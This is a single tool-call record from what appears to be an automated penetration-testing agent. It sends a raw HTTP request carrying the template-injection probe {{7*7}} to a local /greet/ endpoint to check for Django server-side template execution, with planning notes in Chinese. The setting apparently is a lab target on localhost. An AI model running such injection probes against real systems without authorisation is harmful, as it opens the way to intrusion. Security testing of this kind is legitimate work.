# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, expect response containing '49' if SSTI confirmed","directly_call_identifier":"ssti_probe_7x7","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 -c \"\nimport socket\ns = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\ns.settimeout(10)\ns.connect(('127.0.0.1', 32792))\nreq = b'GET /greet/?name={{7*7}} HTTP/1.1\\r\\nHost: localhost\\r\\nAccept: text/html\\r\\n\\r\\n'\ns.send(req)\ndata = b''\nwhile True:\n    try:\n        chunk = s.recv(4096)\n        if not chunk: break\n        data += chunk\n    except: break\ns.close()\nprint(f'Total bytes: {len(data)}')\nprint(data.decode('utf-8', errors='replace'))\n\"","shell":"bash","timeout":15},"next_movements":[{"content":"对 /greet/?name={{7*7}} 注入SSTI载荷验证Django模板执行","id":"ssti_probe_greet_name","op":"add"},{"id":"ssti_probe_greet_name","op":"doing"}]}
```

